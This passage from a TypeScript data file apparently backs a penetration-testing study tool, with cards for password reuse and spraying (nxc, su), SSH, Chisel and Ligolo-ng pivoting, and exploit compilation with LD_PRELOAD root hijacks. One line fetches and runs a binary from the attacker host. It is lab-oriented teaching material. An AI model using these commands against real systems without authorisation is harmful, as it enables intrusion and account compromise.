    look: "One password you already hold. Every other account on this box, once, including root. This is not a wordlist and it is not a domain spray. A finding is su printing a new uid, or nxc printing [+] for an account you were not already using. Authentication failure on every name, including root, is noise. The password is not reused on this host. This is not a wordlist and it is not a domain spray.",
    cmd: `# Linux, on the box. Accounts that have a shell.
awk -F: '$7 ~ /sh$/ {print $1}' /etc/passwd
# each name, this password, once. Then root, once.
su - <user>
su - root
# from Kali. users.txt is that short list. One password.
nxc ssh <ip> -u users.txt -p '<pass>' --continue-on-success
nxc smb <ip> -u users.txt -p '<pass>' --local-auth --continue-on-success
nxc winrm <ip> -u users.txt -p '<pass>' --local-auth --continue-on-success`,
    alive: "su prints a new uid, or nxc prints [+] for an account you were not already using. That output is the finding. A different user accepted the password. Run the OS list again as them.",
    dead: "Authentication failure on every name, including root. The password is not reused on this host. That is not a finding. Every name failed, including root. Do not try the password a second time on this host.",
    next: "A new user means the Linux or Windows list again, as them. The domain spray is the next card, and only after --pass-pol.",
  },
  {
    id: "pw-spray",
    section: "Passwords",
    title: "Spray, do not brute",
    look: "One or two passwords you already found, against users you already enumerated. Lockout is how you fail an AD set. A finding is [+] and a (Pwn3d!) you did not already have, after you read the lockout policy. A wall of STATUS_LOGON_FAILURE is noise. The password is not reused. Stop. Do not spray rockyou, and do not spray when BadPwdCount is close to the threshold.",
    cmd: `# read the lockout before you spray
nxc smb <dc> -u <user> -p '<pass>' --pass-pol
nxc smb <targets> -u users.txt -p '<one-password>' --continue-on-success
# BadPwdCount close to LockoutThreshold: stop
# one password, then wait. not rockyou`,
    alive: "[+] domain\\user:password and a (Pwn3d!) you did not already have. That output is the finding. A new [+] you did not have. Landing checks on that host.",
    dead: "A wall of STATUS_LOGON_FAILURE. The password is not reused. Stop. That is not a finding. A wall of logon failures. Stop. Do not try a second password in the same window.",
    next: "The new [+] is a new host. Landing checks again.",
  },
  {
    id: "pv-when",
    section: "Tunneling",
    title: "When to pivot",
    look: "Run this on the pivot, the machine you already have a shell on. You are looking for a second interface, a route Kali does not have, or a port bound to 127.0.0.1 on that host. If ip a shows only the network you already scanned, you do not need Chisel or Ligolo. A finding is a second NIC such as 172.16.x.x, or a listener on 127.0.0.1 that Kali never saw. One NIC in Kali's subnet, and every listener on 0.0.0.0 for a port you already scanned, is noise. Do not upload Chisel or Ligolo.",
    cmd: `# Linux
ip a; ip route
ss -tlnp
# Windows
ipconfig /all
route print
netstat -ano | findstr LISTENING`,
    alive: `eth1 172.16.x.x
or
127.0.0.1:8080 LISTENING
# That output is the finding. A second network or a localhost-only port. Ligolo for a subnet, Chisel for one port, SSH if you already have SSH.`,
    dead: "One NIC in the same subnet as Kali, and every listener is 0.0.0.0 on a port you already scanned. That is not a finding. No second network and no hidden listener. Do not build a tunnel.",
    next: "Ligolo when you want to scan a whole new subnet. Chisel for one port or a quick SOCKS. SSH when you already have SSH.",
  },
  {
    id: "pv-ssh",
    section: "Tunneling",
    title: "SSH tunnels",
    look: "You already have an SSH login on the pivot, so use it before you upload Ligolo or Chisel. -L is typed on Kali: it opens a port on Kali and the pivot connects onward. -D is a SOCKS proxy that also listens on Kali. -R is the other direction, for a callback, and it is the next card. A finding is the internal site on 127.0.0.1:8080, or proxychains showing open ports you could not see from Kali. channel setup failed, or a remote port that is closed, is noise. The tunnel can be up with nothing behind it. Do not leave three tunnels open.",
    cmd: `# leave the session up. -N means no shell.
# one internal web port
ssh -N -L 8080:127.0.0.1:80 <user>@<pivot>
# a port on a second host the pivot can see
ssh -N -L 8445:<internal>:445 <user>@<pivot>
# SOCKS. proxychains, and nmap must be -sT
ssh -N -D 1080 <user>@<pivot>
proxychains -q nmap -Pn -sT -p 22,80,445 <internal>
# USE IT
# browser on 127.0.0.1:8080 is their site
# nxc against 127.0.0.1 -p 8445 is their SMB, when you forwarded 445`,
    alive: "Your Kali browser on 127.0.0.1:8080 shows the internal site, or proxychains returns open ports. That output is the finding. The forwarded port is the internal service. Enumerate it. nmap through SOCKS is -sT.",
    dead: "channel setup failed or the remote port is closed. The tunnel is up but there is nothing behind it. That is not a finding. The channel failed or the far port is closed. Do not open another forward until you know something is listening.",
    next: "Enumerate what you can now reach. Do not leave three tunnels open.",
  },
  {
    id: "pv-chisel",
    section: "Tunneling",
    title: "Chisel",
    look: "A shell on the pivot, no SSH, and the pivot can reach your Kali IP. The server and the file download both listen on Kali. The client runs on the pivot. SOCKS is for a few hosts and needs proxychains on Kali. One R: line is a single port the pivot can see, shown on a localhost port on Kali. A service bound to 127.0.0.1 on the victim is R:local:127.0.0.1:port, not SOCKS. A whole /24 is Ligolo. A finding is session started and the forwarded port answering. connection refused on 8000 means the server is not listening. That is noise. A timeout means the target cannot route to your VPN IP. A wrong-OS binary is noise. Do not use -sS through SOCKS. A whole subnet is Ligolo, not more SOCKS.",
    cmd: `# Kali first
chisel server -p 8000 --reverse
file chisel
# Linux target. Release binary, not the source page.
curl -o /tmp/chisel http://<KALI>/chisel && chmod +x /tmp/chisel
/tmp/chisel client <KALI>:8000 R:socks
# one port: Kali 8081 -> the target's view of an internal web port
/tmp/chisel client <KALI>:8000 R:8081:<internal>:80
# victim loopback. 127.0.0.1 here is the victim. On Kali you then use 127.0.0.1:8081
/tmp/chisel client <KALI>:8000 R:8081:127.0.0.1:3306
# Kali. /etc/proxychains4.conf ends with: socks5 127.0.0.1 1080
proxychains -q nmap -Pn -sT -p 22,80,445,3389,5985 <internal>
curl -sI http://127.0.0.1:8081/
# USE IT
# the new ports go through the normal service cards
# Windows client is the next Chisel card`,
    alive: "server log: session#1 started, and the forwarded port answers. That output is the finding. A session and an answer on the forwarded port. Service cards, with -sT if you nmap.",
    dead: "connection refused on 8000 (server not listening), or the client binary is the wrong OS. Timeout means the target cannot route to your VPN IP. That is not a finding. Nothing is listening on 8000, the binary is the wrong OS, or the target cannot see Kali. Do not re-upload until that cause is fixed.",
    next: "Scan through the proxy with -sT, not SYN. SYN scans lie through SOCKS.",
  },
  {
    id: "pv-ligolo",
    section: "Tunneling",
    title: "Ligolo-ng",
    look: "Use this when you need a subnet, not one port. The proxy listens on Kali before the agent runs on the pivot. After start, you add a route on Kali, and nmap, nxc, and curl run with no proxychains. The victim's 127.0.0.1 is 240.0.0.1 on that interface. Do not route 127.0.0.0/8. A host that cannot see Kali calls back to the pivot, which is the callback card. A finding is the agent joined, start created the tun, and nmap to the new subnet works without proxychains. An agent that never joins is a wrong IP, a firewall, or a route added before start. file exists on tuntap means the interface is already there. Do not add it twice. Do not route 127.0.0.0/8. 240.0.0.1 is their loopback.",
    cmd: `# Kali, once per boot. 'file exists' means skip the add.
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
# target, release agent, after file says ELF or PE
./agent -connect <KALI>:11601 -ignore-cert
# typed in the proxy window
session
start
# the subnet you saw on the target's ip a / ipconfig
sudo ip route add 172.16.0.0/24 dev ligolo
# if this proxy build has it, autoroute does the same add
# USE IT. Normal tools. No proxychains.
nmap -Pn -sC -sV -p 22,80,445,3389,5985 172.16.0.10
nxc smb 172.16.0.0/24 -u <user> -p '<pass>'
# tear down when the subnet is finished
sudo ip route del 172.16.0.0/24
# victim loopback, after start. 240.0.0.1 means their 127.0.0.1. Never route 127.0.0.0/8.
sudo ip route add 240.0.0.1/32 dev ligolo
nmap -Pn -sT -p <port> 240.0.0.1`,
    alive: "Agent joined, start says tun created, and ping or nmap to 172.16.x.x works. That output is the finding. You can nmap the new subnet with a normal scan. Full methodology again, starting at Nmap.",
    dead: "Agent never joins: wrong IP, firewall, or you started the route before start. 'file exists' on tuntap means the interface is already there. Do not add it twice. That is not a finding. The agent never joins, or you routed before start. Fix that one mistake. Do not start Chisel as well.",
    next: "Treat the new subnet as a new recon. Full methodology again, starting at Nmap.",
  },
  {
    id: "cc-gcc",
    section: "Compile",
    title: "gcc",
    look: "Compile only when a release binary will not do. Do it on the target if gcc is there. A Kali dynamic binary looks for Kali's glibc and dies on an older box. A shared object is not a program. It is a library the dynamic linker maps into a program that is already running. A finding is a statically linked ELF, or a shared object that then makes whoami root. GLIBC_2.34, an #Exploit directive, a broken string, a static binary you tried to hijack, and sudo stripping LD_PRELOAD are noise. They are build mistakes, not a failed exploit. Do not retune the PoC.",
    cmd: `# 1. On the target, if gcc exists. file.c is the source. -o is the output name.
gcc file.c -o out
# 2. What you built. ELF, 32 or 64 bit, static or dynamic.
file out
# 3. Dynamic only. These are the .so files it will open at start. Not copied into the file.
ldd out
# 4. Older target, or you had to compile on Kali. -static copies libc into the file.
gcc -static file.c -o out
file out
ldd out
# 5. A shared object. -shared writes a .so, not a program. -fPIC lets the linker place it at any address.
#    There is no main. A constructor runs when the library is loaded, before the program's main.
gcc -fPIC -shared -nostartfiles -o /tmp/p.so p.c
# 6. LD_PRELOAD, only if sudo -l keeps that variable. Your .so is loaded into the allowed root command.
sudo LD_PRELOAD=/tmp/p.so <allowed-command>
# 7. LD_LIBRARY_PATH. ldd prints a real name. Your file must use that name. The linker looks in /tmp first.
gcc -shared -fPIC -o /tmp/libselinux.so.1 hijack.c
sudo LD_LIBRARY_PATH=/tmp <allowed-command>`,
    alive: `ELF 64-bit LSB executable, statically linked
ldd: not a dynamic executable
# or, for a library
ELF 64-bit LSB shared object
# then whoami is root
# That output is the finding. file says static, or the .so is a shared object and whoami is root. Stop compiling.`,
    dead: `/lib/x86_64-linux-gnu/libc.so.6: version GLIBC_2.34 not found
invalid preprocessing directive #Exploit
missing terminating " character
# ldd: not a dynamic executable, so there is no .so to hijack
# sudo strips LD_PRELOAD, or the SUID binary ignores LD_*
# That is not a finding. GLIBC_2.34, a bad header, or ldd saying there is no .so to hijack. Rebuild once the right way. Do not debug it as a patched bug.`,
    next: "GLIBC_2.34 means you uploaded the dynamic build. Rebuild with -static. #Exploit is an Exploit-DB header, not C. Delete it or make it a // comment. A broken string is a quote split across two lines. Put it back on one line. A .so that is the wrong filename, or a static binary, never loads. That is the linker, not a failed exploit.",
  },
  {
    id: "cc-win",
    section: "Compile",
    title: "Windows cross compile",
    look: "System Type from systeminfo. x64-based PC gets the x64 toolchain. Do not upload a 32-bit exe and call the Potato broken. A finding is PE32+ for an x64 host, at a size close to a known-good build. PE32 on a 64-bit-only tool, or cannot execute, is noise. Check file on Kali before you transfer. Do not call the Potato broken.",
    cmd: `x86_64-w64-mingw32-gcc exploit.c -o exploit.exe
i686-w64-mingw32-gcc exploit.c -o exploit32.exe
file exploit.exe
ls -l exploit.exe`,
    alive: "PE32+ executable (console) x86-64, size in the same range as a known-good build. That output is the finding. PE32+ and a normal size. Transfer, compare size, run once.",
    dead: "PE32 (80386) on a 64-bit-only tool, or the target says cannot execute. Check file on Kali before you transfer. That is not a finding. The wrong bitness. Do not upload it.",
    next: "Transfer, compare size, run once.",
  },
  {
    id: "cc-skip",
    section: "Compile",
    title: "When not to compile",
    look: "If a release binary already exists (PrintSpoofer, GodPotato, chisel, ligolo agent), use the release. Compiling a broken PoC is the slow path. A finding is file saying PE or ELF and a size that matches the release, not 441 bytes. ASCII text or HTML, and head showing <html or Not Found, is noise. Do not debug a file that is not a program. Download the release asset, not the source page.",
    cmd: `file tool.exe
ls -l tool.exe
# GitHub: download the release asset, not the source page
head -c 80 tool.exe
file tool.exe`,
    alive: "file says PE or ELF and the size matches the release (not 441 bytes). That output is the finding. A real PE or ELF at the release size. Use it.",
    dead: "ASCII text or HTML saved as .exe. head shows <html or Not Found. That is not a finding. The file is HTML. Fix the download. Do not compile a broken PoC to replace a release you failed to fetch.",
    next: "Fix the download. Do not debug a file that is not a program.",
  },
];

export const TECHNIQUES: Technique[] = [...BRIEFS, ...CORE, ...MORE_TECHNIQUES, ...PRIVESC_TECHNIQUES, ...COVER, ...SERVICES_MORE, ...COMMANDS, ...API_TECHNIQUES];
